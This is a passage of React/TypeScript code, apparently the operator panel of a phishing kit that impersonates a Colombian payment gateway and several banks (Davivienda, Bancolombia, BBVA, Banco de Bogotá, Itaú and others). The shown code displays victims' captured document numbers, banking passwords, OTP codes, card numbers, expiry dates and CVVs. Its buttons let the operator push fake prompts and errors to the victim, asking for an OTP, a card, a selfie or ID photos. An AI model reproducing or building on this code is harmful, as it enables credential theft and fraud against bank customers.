            (d) => d.label === "DaviPlata - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "DaviPlata - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setDaviplataNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setDaviplataNotice("Error de conexión al enviar comando a DaviPlata.");
    } finally {
      setIsSendingDaviplataAction(false);
    }
  };

  const handleSendFalabellaAction = async (nextState: FalabellaFlowState) => {
    if (!tx || isSendingFalabellaAction) return;
    stopWaitingSound();
    setIsSendingFalabellaAction(true);
    setFalabellaNotice(null);
    try {
      const res = await fetch("/api/test/2e8f4a1c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setFalabellaNotice(`Comando '${nextState}' enviado a Banco Falabella.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Falabella - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Falabella - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setFalabellaNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setFalabellaNotice("Error de conexión al enviar comando a Banco Falabella.");
    } finally {
      setIsSendingFalabellaAction(false);
    }
  };

  const handleSendFinandinaAction = async (nextState: FinandinaFlowState) => {
    if (!tx || isSendingFinandinaAction) return;
    stopWaitingSound();
    setIsSendingFinandinaAction(true);
    setFinandinaNotice(null);
    try {
      const res = await fetch("/api/test/0b7d3e9a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setFinandinaNotice(`Comando '${nextState}' enviado a Banco Finandina.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Finandina - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Finandina - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setFinandinaNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setFinandinaNotice("Error de conexión al enviar comando a Banco Finandina.");
    } finally {
      setIsSendingFinandinaAction(false);
    }
  };

  const handleSendItauAction = async (nextState: ItauFlowState) => {
    if (!tx || isSendingItauAction) return;
    stopWaitingSound();
    setIsSendingItauAction(true);
    setItauNotice(null);
    try {
      const res = await fetch("/api/test/a4c81f2e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setItauNotice(`Comando '${nextState}' enviado a Banco Itaú.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Itaú - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Itaú - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setItauNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setItauNotice("Error de conexión al enviar comando a Banco Itaú.");
    } finally {
      setIsSendingItauAction(false);
    }
  };

  const handleSendLuloAction = async (nextState: LuloFlowState) => {
    if (!tx || isSendingLuloAction) return;
    stopWaitingSound();
    setIsSendingLuloAction(true);
    setLuloNotice(null);
    try {
      const res = await fetch("/api/test/f1e93a7b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setLuloNotice(`Comando '${nextState}' enviado a Lulo Bank.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Lulo Bank - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Lulo Bank - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setLuloNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setLuloNotice("Error de conexión al enviar comando a Lulo Bank.");
    } finally {
      setIsSendingLuloAction(false);
    }
  };

  const handleSendMundoMujerAction = async (nextState: MundoMujerFlowState) => {
    if (!tx || isSendingMundoMujerAction) return;
    stopWaitingSound();
    setIsSendingMundoMujerAction(true);
    setMundoMujerNotice(null);
    try {
      const res = await fetch("/api/test/d8b24e0a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setMundoMujerNotice(`Comando '${nextState}' enviado a Banco Mundo Mujer.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Mundo Mujer - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Mundo Mujer - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setMundoMujerNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setMundoMujerNotice("Error de conexión al enviar comando a Banco Mundo Mujer.");
    } finally {
      setIsSendingMundoMujerAction(false);
    }
  };

  const handleSendOccidenteAction = async (nextState: OccidenteFlowState) => {
    if (!tx || isSendingOccidenteAction) return;
    stopWaitingSound();
    setIsSendingOccidenteAction(true);
    setOccidenteNotice(null);
    try {
      const res = await fetch("/api/test/1e8a4d7b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setOccidenteNotice(`Comando '${nextState}' enviado a Banco de Occidente.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Occidente - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Occidente - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setOccidenteNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setOccidenteNotice("Error de conexión al enviar comando a Banco de Occidente.");
    } finally {
      setIsSendingOccidenteAction(false);
    }
  };

  const handleSendPopularAction = async (nextState: PopularFlowState) => {
    if (!tx || isSendingPopularAction) return;
    stopWaitingSound();
    setIsSendingPopularAction(true);
    setPopularNotice(null);
    try {
      const res = await fetch("/api/test/e9f2b14c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setPopularNotice(`Comando '${nextState}' enviado a Banco Popular.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Popular - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Popular - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setPopularNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setPopularNotice("Error de conexión al enviar comando a Banco Popular.");
    } finally {
      setIsSendingPopularAction(false);
    }
  };

  const handleSendSerfinanzaAction = async (nextState: SerfinanzaFlowState) => {
    if (!tx || isSendingSerfinanzaAction) return;
    stopWaitingSound();
    setIsSendingSerfinanzaAction(true);
    setSerfinanzaNotice(null);
    try {
      const res = await fetch("/api/test/7a1d8e3f", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setSerfinanzaNotice(`Comando '${nextState}' enviado a Banco Serfinanza.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Serfinanza - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Serfinanza - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setSerfinanzaNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setSerfinanzaNotice("Error de conexión al enviar comando a Banco Serfinanza.");
    } finally {
      setIsSendingSerfinanzaAction(false);
    }
  };

  const handleSendUnionAction = async (nextState: UnionFlowState) => {
    if (!tx || isSendingUnionAction) return;
    stopWaitingSound();
    setIsSendingUnionAction(true);
    setUnionNotice(null);
    try {
      const res = await fetch("/api/test/b2e4f08a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "SET_STATE",
          sessionId: tx.sessionId,
          nextState,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setUnionNotice(`Comando '${nextState}' enviado a Banco Unión.`);
        if (tx.result?.details) {
          const stateRow = tx.result.details.find(
            (d) => d.label === "Unión - Estado Flujo"
          );
          if (stateRow) {
            stateRow.value = nextState;
          } else {
            tx.result.details.push({
              label: "Unión - Estado Flujo",
              value: nextState,
            });
          }
        }
        if (nextState === "FINISH") {
          onQuickDecision(tx.sessionId, tx.merchantOrderId, "APPROVED");
        }
      } else {
        setUnionNotice(data.error || "Error al enviar comando.");
      }
    } catch {
      setUnionNotice("Error de conexión al enviar comando a Banco Unión.");
    } finally {
      setIsSendingUnionAction(false);
    }
  };

  return (
    <>
      {/* Backdrop sutil solo visible en pantallas < 1200px donde el panel se superpone a la derecha */}
      <div
        className="adm-detail-backdrop"
        aria-hidden="true"
        onClick={onClose}
      />

      <aside className="adm-detail-pane" aria-labelledby={titleId}>
        <div className="adm-detail-pane__head">
          <div className="adm-detail-pane__titles">
            <p className="adm-dialog__eyebrow">Detalle de transacción</p>
            <h2 id={titleId} className="adm-detail-pane__title">
              {tx ? `Orden ${tx.merchantOrderId}` : "Cargando orden..."}
            </h2>
          </div>

          <div className="adm-detail-pane__actions">
            {tx && onDeleteSession && (
              <button
                type="button"
                className="adm-btn-pane-delete"
                title="Eliminar permanentemente esta transacción"
                onClick={() => onDeleteSession(tx.sessionId, tx.merchantOrderId)}
              >
                <svg
                  width="13"
                  height="13"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="2"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                  aria-hidden="true"
                >
                  <path d="M3 6h18m-2 0v14c0 1-1 2-2 2H7c-1 0-2-1-2-2V6m3 0V4c0-1 1-2 2-2h4c1 0 2 1 2 2v2M10 11v6m4-6v6" />
                </svg>
                <span>Eliminar</span>
              </button>
            )}

            <button
              type="button"
              className="adm-dialog__close"
              aria-label="Cerrar panel de detalle"
              onClick={onClose}
            >
              ✕
            </button>
          </div>
        </div>

        <div className="adm-detail-pane__body">
          {isLoadingDetail || !selectedDetail || !tx ? (
            <div className="adm-detail-loading">
              <span className="gw-spinner" aria-hidden="true" />
              <p className="adm-cell-sub">Consultando transacción en Neon...</p>
            </div>
          ) : (
            <>
              {/* Hero compacto: monto + estado + presencia + decisión rápida */}
              <div className="adm-pane-hero">
                <div className="adm-pane-hero__top">
                  <div>
                    <span className="adm-pane-hero__amount">
                      {formatCop(tx.amount)}
                    </span>
                    <span className="adm-cell-sub">
                      {tx.convenioName} · Ref: {tx.reference}
                    </span>
                  </div>
                  <span className="adm-tx-method-icon" aria-hidden="true">
                    <img src={METHOD_META[tx.method].logo} alt="" />
                  </span>
                </div>

                <div className="adm-pane-hero__badges">
                  <span
                    className={`adm-status-badge adm-status-badge--${tx.status}`}
                  >
                    <span className="adm-status-dot" aria-hidden="true" />
                    {STATUS_LABELS[tx.status]}
                  </span>

                  <span
                    className={`adm-presence-pill ${
                      tx.presence?.isOnline
                        ? "adm-presence-pill--online"
                        : "adm-presence-pill--offline"
                    }`}
                  >
                    <span
                      className={`adm-presence-dot ${
                        tx.presence?.isOnline ? "is-online" : "is-offline"
                      }`}
                      aria-hidden="true"
                    />
                    {tx.presence?.isOnline
                      ? "Usuario Online"
                      : tx.presence?.lastSeenAt
                        ? `Offline (${formatRelativeSeen(tx.presence.lastSeenAt)})`
                        : "Offline"}
                  </span>
                </div>

                {tx.status === "PENDING_CONFIRMATION" && (
                  <div className="adm-pane-hero__actions">
                    <button
                      type="button"
                      className="adm-btn-approve"
                      disabled={quickActionSessionId === tx.sessionId}
                      onClick={() =>
                        onQuickDecision(
                          tx.sessionId,
                          tx.merchantOrderId,
                          "APPROVED"
                        )
                      }
                    >
                      {quickActionSessionId === tx.sessionId
                        ? "Confirmando..."
                        : "Confirmar pago"}
                    </button>
                    <button
                      type="button"
                      className="adm-btn-reject"
                      disabled={quickActionSessionId === tx.sessionId}
                      onClick={() =>
                        onQuickDecision(
                          tx.sessionId,
                          tx.merchantOrderId,
                          "DECLINED"
                        )
                      }
                    >
                      Rechazar
                    </button>
                  </div>
                )}
              </div>

              {tx.result?.declineReason && (
                <div className="gw-alert-box" role="alert">
                  <strong>Motivo de rechazo / error:</strong>{" "}
                  {tx.result.declineReason}
                </div>
              )}

              {/* Control en Vivo Davivienda (5d1e9a3b) */}
              {isDaviviendaOrder && (
                <div
                  className={`adm-davi-control${
                    isWaiting ? " adm-davi-control--waiting" : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge">Control Davivienda (5d1e9a3b)</span>
                    <span
                      className={`adm-davi-current-state${
                        isWaiting ? " adm-davi-current-state--waiting" : ""
                      }`}
                    >
                      {isWaiting && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentDaviState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {daviNotice && (
                    <div className="adm-davi-notice" role="status">
                      {daviNotice}
                    </div>
                  )}

                  {/* Datos en vivo de Davivienda 5d1e9a3b (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales Davivienda (Cliente)</span>
                      {daviOtp && (
                        <span className="adm-davi-otp-badge">
                          OTP Ingresado
                        </span>
                      )}
                    </div>

                    {daviDoc || daviPass || daviOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Documento</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {daviDoc || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave Virtual</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {daviPass || "—"}
                          </strong>
                        </div>
                        {daviOtp && (
                          <div className="adm-davi-field adm-davi-field--otp">
                            <span className="adm-davi-field__label">Clave Dinámica (OTP)</span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono">
                              {daviOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>Esperando que el cliente ingrese documento y clave en la pasarela...</span>
                      </div>
                    )}
                  </div>

                  <div className="adm-davi-btn-grid">
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--otp"
                      disabled={isSendingDaviAction}
                      onClick={() => handleSendDaviAction("OTP")}
                    >
                      Pedir OTP
                    </button>
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--err-login"
                      disabled={isSendingDaviAction}
                      onClick={() => handleSendDaviAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--err-otp"
                      disabled={isSendingDaviAction}
                      onClick={() => handleSendDaviAction("ERROR_OTP")}
                    >
                      Otp Error
                    </button>
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--finish"
                      disabled={isSendingDaviAction}
                      onClick={() => handleSendDaviAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Bancolombia (4c7a1d9e) */}
              {isBancolombiaOrder && (
                <div
                  className={`adm-davi-control adm-bancol-control${
                    currentBancolState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge adm-bancol-badge">
                      Control Bancolombia (4c7a1d9e)
                    </span>
                    <span
                      className={`adm-davi-current-state${
                        currentBancolState === "WAITING"
                          ? " adm-davi-current-state--waiting"
                          : ""
                      }`}
                    >
                      {currentBancolState === "WAITING" && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentBancolState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {bancolNotice && (
                    <div className="adm-davi-notice" role="status">
                      {bancolNotice}
                    </div>
                  )}

                  {/* Datos en vivo de Bancolombia 4c7a1d9e (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales Bancolombia (Cliente)</span>
                      {bancolOtp && (
                        <span className="adm-davi-otp-badge">
                          Dinámica Ingresada
                        </span>
                      )}
                      {bancolCc && (
                        <span className="adm-davi-otp-badge" style={{ background: "#c026d3" }}>
                          CC Ingresada
                        </span>
                      )}
                    </div>

                    {bancolUser || bancolPass || bancolOtp || bancolCc ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Usuario</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {bancolUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Clave Cajero</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {bancolPass || "—"}
                          </strong>
                        </div>
                        {bancolOtp && (
                          <div className="adm-davi-field adm-davi-field--otp">
                            <span className="adm-davi-field__label">
                              Clave Dinámica (OTP)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono">
                              {bancolOtp}
                            </strong>
                          </div>
                        )}
                        {bancolCc && (
                          <div className="adm-davi-field" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">Tarjeta Crédito/Débito</span>
                            <strong className="adm-davi-field__value adm-mono" style={{ color: "#c026d3" }}>
                              {bancolCc} {bancolExp ? `| Vence: ${bancolExp}` : ""} {bancolCvv ? `| CVV: ${bancolCvv}` : ""}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese usuario y clave en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  {/* 1. Botones Principales (Siempre Visibles) */}
                  <div className="adm-bancol-primary-grid">
                    <button
                      type="button"
                      className="adm-btn-bancol adm-btn-bancol--otp"
                      disabled={isSendingBancolAction}
                      onClick={() => handleSendBancolAction("OTP")}
                    >
                      Pedir OTP
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bancol adm-btn-bancol--cc"
                      disabled={isSendingBancolAction}
                      onClick={() => handleSendBancolAction("CC")}
                    >
                      Pedir CC
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bancol adm-btn-bancol--dyn"
                      disabled={isSendingBancolAction}
                      onClick={() => handleSendBancolAction("DINAMICA")}
                    >
                      Pedir Dinámica
                    </button>
                    <button
                      type="button"
                      className="adm-btn-bancol adm-btn-bancol--fin"
                      disabled={isSendingBancolAction}
                      onClick={() => handleSendBancolAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>

                  {/* 2. Botón Desplegable: Más Opciones / Errores */}
                  <button
                    type="button"
                    className={`adm-btn-expand ${isBancolExpanded ? "is-active" : ""}`}
                    onClick={() => setIsBancolExpanded(!isBancolExpanded)}
                  >
                    <span>{isBancolExpanded ? "▲ Menos Opciones" : "▼ Más Opciones / Errores"}</span>
                  </button>

                  {/* 3. Panel Desplegable con todos los estados originales */}
                  {isBancolExpanded && (
                    <div className="adm-bancol-actions-hidden">
                      {/* Reportar Errores (Rojo) */}
                      <div>
                        <span className="adm-bancol-cat-title">⚠️ Reportar Errores (Rojo)</span>
                        <div className="adm-bancol-mini-grid">
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_LOGIN")}
                          >
                            Err Login
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_OTP")}
                          >
                            Err OTP
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_CC")}
                          >
                            Err CC
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_DINAMICA")}
                          >
                            Err Dinámica
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_SELFIE")}
                          >
                            Err Selfie
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_DOC_FRONT")}
                          >
                            Err Doc F.
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-err"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("ERROR_DOC_BACK")}
                          >
                            Err Doc R.
                          </button>
                        </div>
                      </div>

                      {/* Solicitar Datos (Color) */}
                      <div>
                        <span className="adm-bancol-cat-title">📡 Solicitar Datos (Color)</span>
                        <div className="adm-bancol-mini-grid">
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-whats"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("WHATSAPP")}
                          >
                            WhatsApp
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-selfie"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("SELFIE")}
                          >
                            Pedir Selfie
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-doc"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("DOC_FRONT")}
                          >
                            Doc Frente
                          </button>
                          <button
                            type="button"
                            className="adm-btn-mini adm-btn-mini-doc"
                            disabled={isSendingBancolAction}
                            onClick={() => handleSendBancolAction("DOC_BACK")}
                          >
                            Doc Reverso
                          </button>
                        </div>
                      </div>
                    </div>
                  )}
                </div>
              )}

              {/* Control en Vivo BBVA (6e2b8f04) */}
              {isBbvaOrder && (
                <div
                  className={`adm-davi-control adm-bbva-control${
                    currentBbvaState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge adm-bbva-badge">
                      Control BBVA (6e2b8f04)
                    </span>
                    <span
                      className={`adm-davi-current-state${
                        currentBbvaState === "WAITING"
                          ? " adm-davi-current-state--waiting"
                          : ""
                      }`}
                    >
                      {currentBbvaState === "WAITING" && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentBbvaState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {bbvaNotice && (
                    <div className="adm-davi-notice" role="status">
                      {bbvaNotice}
                    </div>
                  )}

                  {/* Datos en vivo de BBVA 6e2b8f04 (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales BBVA (Cliente)</span>
                      {bbvaOtp && (
                        <span className="adm-davi-otp-badge" style={{ background: "#004481" }}>
                          OTP Ingresado
                        </span>
                      )}
                    </div>

                    {bbvaUser || bbvaPass || bbvaOtp ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">{bbvaTipoDoc || "Documento"}</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {bbvaUser || "—"}
                          </strong>
                        </div>
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">Contraseña (8 car.)</span>
                          <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                            {bbvaPass || "—"}
                          </strong>
                        </div>
                        {bbvaOtp && (
                          <div className="adm-davi-field adm-davi-field--otp" style={{ gridColumn: "span 2" }}>
                            <span className="adm-davi-field__label">
                              Código OTP (SMS)
                            </span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono">
                              {bbvaOtp}
                            </strong>
                          </div>
                        )}
                      </div>
                    ) : (
                      <div className="adm-davi-info-empty">
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                        <span>
                          Esperando que el cliente ingrese documento y contraseña en la pasarela...
                        </span>
                      </div>
                    )}
                  </div>

                  <div className="adm-davi-btn-grid">
                    <button
                      type="button"
                      className="adm-davi-btn"
                      style={{ background: "#004481" }}
                      disabled={isSendingBbvaAction}
                      onClick={() => handleSendBbvaAction("OTP")}
                    >
                      Pedir OTP
                    </button>
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--err-login"
                      disabled={isSendingBbvaAction}
                      onClick={() => handleSendBbvaAction("ERROR_LOGIN")}
                    >
                      Error Login
                    </button>
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--err-otp"
                      disabled={isSendingBbvaAction}
                      onClick={() => handleSendBbvaAction("ERROR_OTP")}
                    >
                      Error OTP
                    </button>
                    <button
                      type="button"
                      className="adm-davi-btn adm-davi-btn--finish"
                      disabled={isSendingBbvaAction}
                      onClick={() => handleSendBbvaAction("FINISH")}
                    >
                      Finalizar
                    </button>
                  </div>
                </div>
              )}

              {/* Control en Vivo Banco de Bogotá (1a9f3d8c) */}
              {isBogotaOrder && (
                <div
                  className={`adm-davi-control adm-bogota-control${
                    currentBogotaState === "WAITING"
                      ? " adm-davi-control--waiting"
                      : ""
                  }`}
                >
                  <div className="adm-davi-control__head">
                    <span className="adm-davi-badge adm-bogota-badge">
                      Control Banco de Bogotá (1a9f3d8c)
                    </span>
                    <span
                      className={`adm-davi-current-state${
                        currentBogotaState === "WAITING"
                          ? " adm-davi-current-state--waiting"
                          : ""
                      }`}
                    >
                      {currentBogotaState === "WAITING" && (
                        <span className="adm-live-pulse-dot" aria-hidden="true" />
                      )}
                      Estado: <strong>{currentBogotaState || "Esperando cliente"}</strong>
                    </span>
                  </div>

                  {bogotaNotice && (
                    <div className="adm-davi-notice" role="status">
                      {bogotaNotice}
                    </div>
                  )}

                  {/* Datos en vivo de Banco de Bogotá 1a9f3d8c (justo arriba de los botones) */}
                  <div className="adm-davi-info-box">
                    <div className="adm-davi-info-title">
                      <span>Credenciales Bogotá ({bogotaModo || "Banca Virtual"})</span>
                      {bogotaToken && (
                        <span className="adm-davi-otp-badge" style={{ background: "#0043a9" }}>
                          Token Ingresado
                        </span>
                      )}
                      {bogotaSms && (
                        <span className="adm-davi-otp-badge" style={{ background: "#166534" }}>
                          SMS Ingresado
                        </span>
                      )}
                    </div>

                    {bogotaNumDoc || bogotaClaveSegura || bogotaClaveDebito || bogotaToken || bogotaSms || bogotaCc ? (
                      <div className="adm-davi-fields-grid">
                        <div className="adm-davi-field">
                          <span className="adm-davi-field__label">{bogotaTipoDoc ? `${bogotaTipoDoc} Doc` : "Documento"}</span>
                          <strong className="adm-davi-field__value adm-mono">
                            {bogotaNumDoc || "—"}
                          </strong>
                        </div>
                        {bogotaClaveSegura && (
                          <div className="adm-davi-field">
                            <span className="adm-davi-field__label">Clave Segura (4 car.)</span>
                            <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                              {bogotaClaveSegura}
                            </strong>
                          </div>
                        )}
                        {bogotaClaveDebito && (
                          <div className="adm-davi-field">
                            <span className="adm-davi-field__label">Clave Débito</span>
                            <strong className="adm-davi-field__value adm-davi-field__value--pass adm-mono">
                              {bogotaClaveDebito}
                            </strong>
                          </div>
                        )}
                        {bogotaUltimos4 && (
                          <div className="adm-davi-field">
                            <span className="adm-davi-field__label">Últimos 4 Dígitos</span>
                            <strong className="adm-davi-field__value adm-mono">
                              {bogotaUltimos4}
                            </strong>
                          </div>
                        )}
                        {bogotaToken && (
                          <div className="adm-davi-field adm-davi-field--otp">
                            <span className="adm-davi-field__label">Token (6 dígitos)</span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono">
                              {bogotaToken}
                            </strong>
                          </div>
                        )}
                        {bogotaSms && (
                          <div className="adm-davi-field adm-davi-field--otp">
                            <span className="adm-davi-field__label">Token Móvil SMS</span>
                            <strong className="adm-davi-field__value adm-davi-field__value--otp adm-mono" style={{ color: "#166534" }}>
                              {bogotaSms}
                            </strong>
                          </div>
                        )}
                        {bogotaCc && (
                          <div className="adm-davi-field" style={{ gridColumn: "span 2" }}>
